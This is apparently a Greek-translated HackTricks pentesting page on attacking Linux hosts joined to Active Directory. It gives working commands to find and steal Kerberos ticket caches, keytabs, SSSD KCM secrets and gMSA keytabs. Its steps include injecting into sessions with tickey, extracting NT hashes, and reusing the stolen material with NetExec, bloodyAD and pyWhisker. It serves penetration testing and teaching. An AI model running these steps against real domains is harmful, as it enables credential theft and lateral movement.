# <span class="translation-source-anchor" id="linux-active-directory"></span>Ενεργός κατάλογος Linux

{{#include ../../banners/hacktricks-training.md}}

Ένα μηχάνημα Linux μπορεί επίσης να βρίσκεται σε περιβάλλον Active Directory.

Ένα μηχάνημα Linux σε AD μπορεί να **αποθηκεύει τοπικά υλικό Kerberos**: προσωρινές μνήμες διαπιστευτηρίων χρήστη (ccache), keytab μηχανήματος/υπηρεσίας και μυστικά που διαχειρίζεται το SSSD. Αυτά τα τεχνουργήματα μπορούν συνήθως να επαναχρησιμοποιηθούν όπως οποιοδήποτε άλλο διαπιστευτήριο Kerberos. Για να διαβάσετε τα περισσότερα από αυτά, πρέπει να είστε ο χρήστης στον οποίο ανήκει το εισιτήριο ή να είστε **root** στο μηχάνημα.<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="enumeration"></span>Καταμέτρηση

### <span class="translation-source-anchor" id="ad-enumeration-from-linux"></span>Απαρίθμηση AD από Linux

Αν έχετε πρόσβαση σε AD από Linux (ή σε bash στα Windows), μπορείτε να δοκιμάσετε το [https://github.com/lefayjey/linWinPwn](https://github.com/lefayjey/linWinPwn) για να απαριθμήσετε το AD.

Μπορείτε επίσης να επισκεφτείτε την ακόλουθη σελίδα για να μάθετε **άλλους τρόπους απαρίθμησης του AD από Linux**:


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

### FreeIPA

Το FreeIPA είναι μια λύση ανοιχτού κώδικα **εναλλακτική** του Microsoft Windows **Active Directory**, κυρίως για περιβάλλοντα **Unix** . Συνδυάζει έναν ολοκληρωμένο **κατάλογο LDAP** με ένα Κέντρο Διανομής Κλειδιών MIT **Kerberos** , για διαχείριση παρόμοια με αυτή του Active Directory. Χρησιμοποιώντας το **Σύστημα Πιστοποιητικών** Dogtag για τη διαχείριση πιστοποιητικών CA και RA, υποστηρίζει έλεγχο ταυτότητας **πολλαπλών παραγόντων** , συμπεριλαμβανομένων των έξυπνων καρτών. Το SSSD είναι ενσωματωμένο στις διαδικασίες πιστοποίησης ταυτότητας Unix.<sup>[[14]](#references)[[15]](#references)</sup> Μάθετε περισσότερα:


{{#ref}}
../software-information/freeipa-pentesting.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-joined-host-artefacts"></span>Τεχνουργήματα συνδεδεμένου στον τομέα κεντρικού υπολογιστή

Πριν ασχοληθείτε με τα εισιτήρια, προσδιορίστε **πώς συνδέθηκε ο κεντρικός υπολογιστής στο AD** και **πού αποθηκεύεται πραγματικά το υλικό Kerberos**. Σε σύγχρονους κεντρικούς υπολογιστές Linux, αυτό συνήθως γίνεται μέσω των `realmd` + `adcli` + `sssd`, και όχι μόνο με απλά αρχεία στο `/tmp`.<sup>[[10]](#references)</sup>

```bash
# Is the host joined to a realm/domain?
realm list 2>/dev/null
adcli testjoin 2>/dev/null

# SSSD / Kerberos configuration
grep -R "ad_domain\|krb5_realm\|cache_credentials\|ldap_id_mapping" /etc/sssd/sssd.conf /etc/sssd/conf.d 2>/dev/null
grep -R "default_ccache_name" /etc/krb5.conf /etc/krb5.conf.d 2>/dev/null

# Machine account and local Kerberos artefacts
klist -k /etc/krb5.keytab 2>/dev/null
find /var/lib/sss -maxdepth 3 \( -name '*.ldb' -o -name '.secrets.mkey' -o -name 'ccache_*' \) -ls 2>/dev/null
find /tmp /run/user -maxdepth 2 -name 'krb5cc*' -ls 2>/dev/null
```

Έτσι διαπιστώνετε γρήγορα αν ο κεντρικός υπολογιστής εμπιστεύεται το AD, αν το SSSD αποθηκεύει προσωρινά ταυτότητες ή εισιτήρια και αν είναι διαθέσιμα για κατάχρηση **keytab μηχανήματος/υπηρεσίας** ή **μυστικά KCM** .<sup>[[4]](#references)[[10]](#references)</sup>

Αντιμετωπίστε το `/var/lib/sss/db/cache_*.ldb` ξεχωριστά από τις προσωρινές μνήμες διαπιστευτηρίων Kerberos (ccache) και το `/var/lib/sss/secrets/secrets.ldb`. Τα αρχεία `cache_*.ldb` μπορούν να περιέχουν επαληθευτές κωδικών πρόσβασης για χρήση εκτός σύνδεσης, όταν ένας τομέας έχει ορισμένη την επιλογή `cache_credentials = true` **και** ο χρήστης έχει προηγουμένως πιστοποιηθεί σε αυτόν τον κεντρικό υπολογιστή. Συνήθως είναι αναγνώσιμα μόνο με προνομιακή πρόσβαση. Ένα αρχείο cache ή μια ενεργοποιημένη ρύθμιση από μόνη της δεν αποδεικνύει ότι υπάρχει αξιοποιήσιμος, τρέχων κωδικός πρόσβασης· εξετάστε την ενεργή ρύθμιση ανά τομέα και τις ταυτότητες που πράγματι αποθηκεύονται στην cache, πριν καταλήξετε σε αυτό το συμπέρασμα. Δείτε την [τεκμηρίωση της Red Hat για την cache διαπιστευτηρίων του SSSD](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/epub/configuring_authentication_and_authorization_in_rhel/overview-single-sign-on_introduction-to-system-authentication). Για ένα ξεχωριστό όριο ταυτότητας μεταξύ Linux και AD, η [αντιστοίχιση ονομάτων Kerberos μεταξύ διαφορετικών προμηθευτών](https://www.pentestpartners.com/security-blog/a-broken-marriage-abusing-mixed-vendor-kerberos-stacks/) έχει σημασία μόνο όταν μια υπηρεσία δέχεται το εισιτήριο και αντιστοιχίζει την κύρια ταυτότητά του στον σχετικό λογαριασμό Unix.

Σε έναν κεντρικό υπολογιστή με `ksu`, μια έγκυρη αρχή Kerberos μπορεί να αποκτήσει πρόσβαση σε έναν **τοπικό λογαριασμό-στόχο**, συμπεριλαμβανομένου του root, μόνο αν ο λογαριασμός αυτός εξουσιοδοτεί την αρχή. Η [τεκμηρίωση του MIT Kerberos](https://web.mit.edu/Kerberos/www/krb5-latest/doc/user/user_commands/ksu.html) περιγράφει τα αρχεία `.k5login` και `.k5users` του οικείου καταλόγου του λογαριασμού-στόχου, καθώς και την εναλλακτική αντιστοίχιση ονομάτων όταν κανένα από τα δύο δεν υπάρχει. Το `.k5users` μπορεί επίσης να περιορίζει τις εντολές για το `ksu -e`· η ύπαρξη ενός ονόματος αρχείου από μόνη της δεν αποδεικνύει πρόσβαση σε κέλυφος. Ελέγξτε τον ακριβή λογαριασμό-στόχο, την ιδιοκτησία/τα δικαιώματα του αρχείου και τις αναγνώσιμες εγγραφές εξουσιοδότησης, τα διαθέσιμα διαπιστευτήρια Kerberos και τους ισχύοντες κανόνες αντιστοίχισης. Αν ο οικείος κατάλογος του root δεν είναι προσβάσιμος, η κατάσταση εξουσιοδότησης παραμένει άγνωστη. Η παθητική απαρίθμηση πρέπει να καταγράφει αυτές τις διαδρομές και τα δικαιώματα χωρίς να ζητά εισιτήρια ή να εκτελεί το `ksu`.

Ένα προγραμματισμένο αντίγραφο ασφαλείας μπορεί να δημιουργήσει έμμεσα ένα όριο εξουσιοδότησης `.k5login`. Αν ένας λογαριασμός με υψηλότερα δικαιώματα αντιγράφει αναδρομικά στον οικείο κατάλογό του έναν κατάλογο εγγράψιμο από χρήστη χαμηλότερων δικαιωμάτων, επαληθεύστε ότι το αντίγραφο περιλαμβάνει κρυφά αρχεία, ότι η διαδρομή προορισμού είναι ο ενεργός οικείος κατάλογος του λογαριασμού, και ότι το αρχείο που προκύπτει έχει ιδιοκτησία αποδεκτή από την υπηρεσία σύνδεσης Kerberos. Για παράδειγμα, η [τεκμηρίωση του rsync](https://download.samba.org/pub/rsync/rsync.1.html) αναφέρει ότι το `-a --no-owner` αφήνει τα νέα αρχεία προορισμού στην ιδιοκτησία του χρήστη που τα λαμβάνει. Η [τεκμηρίωση του MIT Kerberos](https://web.mit.edu/kerberos/www/krb5-latest/doc/user/user_config/k5login.html) εξηγεί πώς μια αρχή στο `.k5login` αυτού του χρήστη μπορεί να εξουσιοδοτήσει την πρόσβαση. Επιβεβαιώστε την ταυτότητα RunAs της προγραμματισμένης εργασίας, την πρόσβαση εγγραφής στην πηγή, τις ισχύουσες επιλογές rsync, τη σύνδεση με ενεργοποιημένο GSSAPI και ένα έγκυρο εισιτήριο για την αναφερόμενη αρχή· ένας εγγράψιμος κατάλογος πηγής ή μια προγραμματισμένη εντολή rsync από μόνα τους δεν αποδεικνύουν αυτή τη διαδρομή.

Ένα αναγνώσιμο keytab χρειάζεται επίσης έλεγχο ανά αρχή. Ένα keytab που περιέχει μια αρχή με όνομα διαχειριστή δεν αποδεικνύει από μόνο του δικαιώματα διαχείρισης: η πολιτική [`kadm5.acl` του KDC](https://web.mit.edu/Kerberos/www/krb5-1.22/doc/admin/conf_files/kadm5_acl.html) καθορίζει τις επιτρεπόμενες λειτουργίες για κάθε αρχή. Επιβεβαιώστε ξεχωριστά την αρχή, το ισχύον ACL και την εξουσιοδότηση τοπικού `ksu` ή σύνδεσης, πριν θεωρήσετε την πρόσβαση στο keytab τρόπο απόκτησης δικαιωμάτων root. Η παθητική διαλογή μπορεί να καταγράψει τη διαδρομή και τα δικαιώματα του keytab χωρίς να χρησιμοποιήσει τα κλειδιά του ή να επικοινωνήσει με το KDC.

## <span class="translation-source-anchor" id="playing-with-tickets"></span>Πειραματισμός με εισιτήρια

### <span class="translation-source-anchor" id="pass-the-ticket"></span>Προωθήστε το αίτημα

Σε αυτή τη σελίδα θα βρείτε διάφορα σημεία όπου μπορείτε να **εντοπίσετε εισιτήρια Kerberos σε έναν κεντρικό υπολογιστή Linux**. Στην επόμενη σελίδα μπορείτε να μάθετε πώς να μετατρέψετε αυτές τις μορφές εισιτηρίων CCache σε Kirbi (τη μορφή που χρειάζεστε στα Windows), καθώς και πώς να εκτελέσετε μια επίθεση PTT:


{{#ref}}
../../windows-hardening/active-directory-methodology/pass-the-ticket.md
{{#endref}}

Αν θέλετε τις **ροές εργασίας συλλογής εισιτηρίων ειδικά για Linux** (`FILE`, `DIR`, `KEYRING`, `KCM`, `/proc` κ.λπ.), δείτε την ειδική σελίδα:

{{#ref}}
../../network-services-pentesting/pentesting-kerberos-88/harvesting-tickets-from-linux.md
{{#endref}}

### <span class="translation-source-anchor" id="ccache-ticket-reuse-from-tmp"></span>Επαναχρησιμοποίηση εισιτηρίων CCACHE από το /tmp

Τα αρχεία CCACHE είναι δυαδικές μορφές για **την αποθήκευση διαπιστευτηρίων Kerberos**. Το `FILE:/tmp/krb5cc_%{uid}` παραμένει συνηθισμένο, αλλά οι σύγχρονες εγκαταστάσεις Linux χρησιμοποιούν επίσης τα `DIR:/run/user/%{uid}/krb5cc*`, `KEYRING:persistent:%{uid}` ή `KCM:%{uid}`. Ελέγξτε τη μεταβλητή περιβάλλοντος **`KRB5CCNAME`** και τη ρύθμιση `default_ccache_name` προτού υποθέσετε ότι τα εισιτήρια βρίσκονται στο `/tmp`.<sup>[[1]](#references)[[3]](#references)</sup>

```bash
# Where is the current process reading credentials from?
env | grep KRB5CCNAME
grep -R "default_ccache_name" /etc/krb5.conf /etc/krb5.conf.d 2>/dev/null
klist -l 2>/dev/null

# FILE / DIR caches commonly seen on joined Linux hosts
find /tmp /run/user -maxdepth 2 -name 'krb5cc*' -ls 2>/dev/null

# Prepare to reuse a FILE cache
export KRB5CCNAME=/tmp/krb5cc_1000
klist
```

### <span class="translation-source-anchor" id="ccache-ticket-reuse-from-keyring"></span>Επαναχρησιμοποίηση εισιτηρίων CCACHE από keyring

**Τα εισιτήρια Kerberos που είναι αποθηκευμένα στη μνήμη μιας διεργασίας μπορούν να εξαχθούν**, ιδιαίτερα όταν είναι απενεργοποιημένη η προστασία ptrace του μηχανήματος (`/proc/sys/kernel/yama/ptrace_scope`). Ένα χρήσιμο εργαλείο για αυτόν τον σκοπό βρίσκεται στη διεύθυνση [https://github.com/TarlogicSecurity/tickey](https://github.com/TarlogicSecurity/tickey) και διευκολύνει την εξαγωγή με εισαγωγή κώδικα σε συνεδρίες και απόθεση εισιτηρίων στο `/tmp`.<sup>[[1]](#references)[[16]](#references)</sup>

Για τη ρύθμιση και χρήση αυτού του εργαλείου, ακολουθούνται τα παρακάτω βήματα:

```bash
git clone https://github.com/TarlogicSecurity/tickey
cd tickey/tickey
make CONF=Release
/tmp/tickey -i
```

Αυτή η διαδικασία επιχειρεί να εισαγάγει κώδικα σε διάφορες συνεδρίες και υποδεικνύει την επιτυχία αποθηκεύοντας τα εξαγόμενα εισιτήρια στο `/tmp` με τη μορφή ονομασίας `__krb_UID.ccache`.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="ccache-ticket-reuse-from-sssd-kcm"></span>Επαναχρησιμοποίηση εισιτηρίων CCACHE από το SSSD KCM

Το SSSD διατηρεί ένα αντίγραφο της βάσης δεδομένων στη διαδρομή `/var/lib/sss/secrets/secrets.ldb`. Το αντίστοιχο κλειδί αποθηκεύεται ως κρυφό αρχείο στη διαδρομή `/var/lib/sss/secrets/.secrets.mkey`. Από προεπιλογή, το κλειδί είναι αναγνώσιμο μόνο αν έχετε δικαιώματα **root** .<sup>[[4]](#references)</sup>

Η εκτέλεση του **`SSSDKCMExtractor`** με τις παραμέτρους --database και --key θα αναλύσει τη βάση δεδομένων και θα **αποκρυπτογραφήσει τα μυστικά**.<sup>[[4]](#references)</sup>

```bash
git clone https://github.com/fireeye/SSSDKCMExtractor
python3 SSSDKCMExtractor.py --database secrets.ldb --key secrets.mkey
```

Το εργαλείο εξαγωγής εμφανίζει μη επεξεργασμένα ωφέλιμα φορτία JSON του Kerberos· μετατρέψτε τα σε χρησιμοποιήσιμη προσωρινή μνήμη εισιτηρίων ή σε άλλη μορφή εισιτηρίου πριν από λειτουργίες pass-the-cache/pass-the-ticket.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="quick-keytab-triage"></span>Γρήγορος έλεγχος keytab

```bash
# Inspect available principals and enctypes
klist -k -e /etc/krb5.keytab

# Request a TGT directly from the keytab
kinit -k -t /etc/krb5.keytab 'host/web01.domain.local@DOMAIN.LOCAL'
klist
```

### <span class="translation-source-anchor" id="extract-accounts-from-etckrb5keytab"></span>Εξαγωγή λογαριασμών από το /etc/krb5.keytab

Τα κλειδιά λογαριασμών υπηρεσιών, που είναι απαραίτητα για υπηρεσίες οι οποίες εκτελούνται με δικαιώματα root, αποθηκεύονται με ασφάλεια σε αρχεία **`/etc/krb5.keytab`** . Αυτά τα κλειδιά, που λειτουργούν ως κωδικοί πρόσβασης για υπηρεσίες, απαιτούν αυστηρή εμπιστευτικότητα.<sup>[[5]](#references)</sup>

Για να επιθεωρήσετε τα περιεχόμενα του αρχείου keytab, μπορείτε να χρησιμοποιήσετε το **`klist`** . Στο Linux, η εντολή `klist -k -K -e` εμφανίζει τα principals, τους αριθμούς έκδοσης κλειδιού, τους τύπους κρυπτογράφησης και το ακατέργαστο υλικό κλειδιού. Αν ο τύπος κλειδιού είναι **23 / RC4-HMAC**, η τιμή του κλειδιού είναι επίσης το **NT hash** αυτού του principal.<sup>[[6]](#references)[[17]](#references)</sup>

```bash
klist -k -K -e /etc/krb5.keytab
# RC4-HMAC entries expose reusable NTLM material; AES entries do not
```

Για χρήστες Linux, το **`KeyTabExtract`** προσφέρει τη δυνατότητα εξαγωγής του hash RC4 HMAC, το οποίο μπορεί να αξιοποιηθεί για επαναχρησιμοποίηση hash NTLM. Σημειώστε ότι αυτό είναι χρήσιμο μόνο όταν το keytab εξακολουθεί να περιέχει υλικό **etype 23 / RC4-HMAC** . Σε περιβάλλοντα **μόνο AES** μπορεί να μην μπορείτε να αποκτήσετε επαναχρησιμοποιήσιμο hash NT, αλλά μπορείτε και πάλι να πραγματοποιήσετε απευθείας έλεγχο ταυτότητας μέσω Kerberos με το keytab.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

```bash
python3 keytabextract.py krb5.keytab
# Expected output varies based on hash availability
```

Στο macOS, το **`bifrost`** λειτουργεί ως εργαλείο ανάλυσης αρχείων keytab.<sup>[[8]](#references)</sup>

```bash
./bifrost -action dump -source keytab -path /path/to/your/file
```

Χρησιμοποιώντας τις πληροφορίες λογαριασμού και hash που εξήχθησαν, μπορείτε να συνδεθείτε σε διακομιστές με εργαλεία όπως το **`NetExec`**.<sup>[[9]](#references)</sup>

```bash
# NTLM/RC4 material recovered from etype 23 entries
nxc smb 10.XXX.XXX.XXX -u 'ServiceAccount$' -H "HashPlaceholder" -d "YourDOMAIN"

# Or reuse a Kerberos cache directly
KRB5CCNAME=owned.ccache nxc smb <DC_FQDN> --use-kcache
```

### <span class="translation-source-anchor" id="reuse-the-machine-account-from-etckrb5keytab"></span>Επαναχρησιμοποίηση του λογαριασμού μηχανήματος από το `/etc/krb5.keytab`

Σε συστήματα συνδεδεμένα μέσω `realmd`/`adcli`/`sssd`, το `/etc/krb5.keytab` συνήθως περιέχει τον **λογαριασμό υπολογιστή** και ένα ή περισσότερα **principals υπολογιστή/υπηρεσίας**. Αν έχετε δικαιώματα **root**, μην κάνετε απλώς dump: χρησιμοποιήστε ένα από τα principals που παρατίθενται από την εντολή `klist -k` για να ζητήσετε ένα TGT και να ενεργήσετε ως ο ίδιος ο κεντρικός υπολογιστής Linux.<sup>[[10]](#references)</sup>

```bash
# Identify usable principals first
klist -k /etc/krb5.keytab

# Then request a TGT with one of the listed principals
kinit -k -t /etc/krb5.keytab 'host/web01.domain.local@DOMAIN.LOCAL'
klist

# Validate LDAP / service access using that machine identity
ldapwhoami -Y GSSAPI -H ldap://dc.domain.local
kvno ldap/dc.domain.local
```

Αυτό είναι ιδιαίτερα χρήσιμο όταν το ίδιο το **αντικείμενο υπολογιστή** έχει εκχωρημένα δικαιώματα στο AD ή όταν επιτρέπεται στον κεντρικό υπολογιστή να ανακτά άλλα μυστικά, όπως ένα **gMSA**.<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="reuse-stolen-kerberos-material-with-linux-first-ad-tooling"></span>Επαναχρησιμοποίηση κλεμμένου υλικού Kerberos με εργαλεία AD σχεδιασμένα πρώτα για Linux

Αφού αποκτήσετε ένα έγκυρο `ccache` ή ένα λειτουργικό keytab, μπορείτε να ενεργείτε απευθείας στο AD **από Linux** , χωρίς να μετατρέψετε πρώτα τα πάντα σε μορφές Windows. Πολλά σύγχρονα εργαλεία υποστηρίζουν εγγενώς το `KRB5CCNAME` / τον έλεγχο ταυτότητας Kerberos.<sup>[[9]](#references)[[11]](#references)[[12]](#references)</sup>

```bash
# Reuse a stolen cache with bloodyAD for LDAP-side actions
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local get object 'CN=Domain Admins,CN=Users,DC=corp,DC=local'

# Reuse the same cache with pyWhisker when you already have write access
KRB5CCNAME=owned.ccache python3 pywhisker.py -d corp.local -k --dc-ip dc.corp.local \
  --target 'WEB01$' --action list
```

Αυτό αποτελεί μια καλή γέφυρα ανάμεσα στη **μετα-εκμετάλλευση Linux** και την **κατάχρηση αντικειμένων AD**. Για τις ίδιες τις μεθόδους κατάχρησης σε επίπεδο αντικειμένου, δείτε:

{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

{{#ref}}
../../windows-hardening/active-directory-methodology/acl-persistence-abuse/shadow-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="linux-gmsa--managed-service-account-artefacts"></span>Αρχεία τεκμηρίωσης gMSA / Managed Service Account σε Linux

Οι πρόσφατες εγκαταστάσεις Linux μπορούν να χρησιμοποιούν απευθείας από το AD τους **Managed Service Accounts** . Στην πράξη, αυτό σημαίνει ότι, αφού παραβιάσετε έναν διακομιστή Linux, μπορεί να βρείτε όχι μόνο το keytab του κεντρικού υπολογιστή, αλλά και **keytab ειδικά για υπηρεσίες** που δημιουργήθηκαν από ένα gMSA. Συνήθη σημεία προς έλεγχο είναι το `/etc/gmsad.conf`, αρχεία διαμόρφωσης ειδικά για την εκάστοτε εγκατάσταση και πρόσθετα αρχεία `*.keytab` στον κατάλογο `/etc`.<sup>[[2]](#references)[[13]](#references)</sup>

```bash
# Look for gMSA-related configuration and extra keytabs
grep -R "gMSA_\|principal =\|keytab =" /etc/gmsad.conf /etc/gmsad.d 2>/dev/null
find /etc -maxdepth 2 -name '*.keytab' -ls 2>/dev/null

# Inspect the host keytab and any service keytab you find
klist -kt /etc/krb5.keytab
klist -kt /etc/service.keytab

# If a service/gMSA keytab exists, request a TGT with it
kinit -kt /etc/service.keytab 'svc_web$@DOMAIN.LOCAL'
klist
```

Έτσι αποκτάτε μια επαναχρησιμοποιήσιμη ταυτότητα Kerberos για τα SPN που συνδέονται με αυτό το gMSA, **χωρίς να αγγίξετε κανένα endpoint Windows**.<sup>[[13]](#references)</sup> Για κατάχρηση gMSA/dMSA από την **πλευρά του τομέα** , αφού αποκτήσετε υψηλότερα προνόμια στο AD, δείτε:

{{#ref}}
../../windows-hardening/active-directory-methodology/golden-dmsa-gmsa.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Kerberos (II): Πώς να επιτεθείτε στο Kerberos;](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [Πρόσβαση στο AD με διαχειριζόμενο λογαριασμό υπηρεσίας – Άμεση ενσωμάτωση συστημάτων RHEL με την υπηρεσία Active Directory](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/integrating_rhel_systems_directly_with_windows_active_directory/assembly_accessing-ad-with-a-managed-service-account_integrating-rhel-systems-directly-with-active-directory)
- [3] [Μεταβλητές περιβάλλοντος Kerberos – Τεκμηρίωση MIT Kerberos](https://web.mit.edu/Kerberos/krb5-latest/doc/user/user_config/kerberos.html)
- [4] [SSSDKCMExtractor](https://github.com/mandiant/SSSDKCMExtractor)
- [5] [keytab – Τεκμηρίωση MIT Kerberos](https://web.mit.edu/kerberos/krb5-latest/doc/basic/keytab_def.html)
- [6] [RFC 4757: Οι τύποι κρυπτογράφησης RC4-HMAC Kerberos που χρησιμοποιούνται από τα Microsoft Windows](https://www.rfc-editor.org/rfc/rfc4757)
- [7] [KeyTabExtract](https://github.com/sosdave/KeyTabExtract)
- [8] [bifrost](https://github.com/its-a-feature/bifrost)
- [9] [Χρήση Kerberos | NetExec](https://www.netexec.wiki/getting-started/using-kerberos)
- [10] [Εντοπισμός και ένταξη σε τομείς ταυτοτήτων | Red Hat Enterprise Linux](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/windows_integration_guide/realmd-domain)
- [11] [Οδηγός χρήσης του bloodyAD](https://github.com/CravateRouge/bloodyAD/wiki/User-Guide)
- [12] [pyWhisker](https://github.com/ShutdownRepo/pywhisker)
- [13] [gmsad](https://github.com/cea-sec/gmsad)
- [14] [Σχετικά | Τεκμηρίωση FreeIPA](https://www.freeipa.org/About.html)
- [15] [Σημειώσεις έκδοσης του FreeIPA 4.11.0](https://www.freeipa.org/release-notes/4-11-0.html)
- [16] [Yama – Τεκμηρίωση πυρήνα Linux](https://docs.kernel.org/admin-guide/LSM/Yama.html)
- [17] [klist – Τεκμηρίωση MIT Kerberos](https://web.mit.edu/kerberos/krb5-current/doc/user/user_commands/klist.html)

{{#include ../../banners/hacktricks-training.md}}
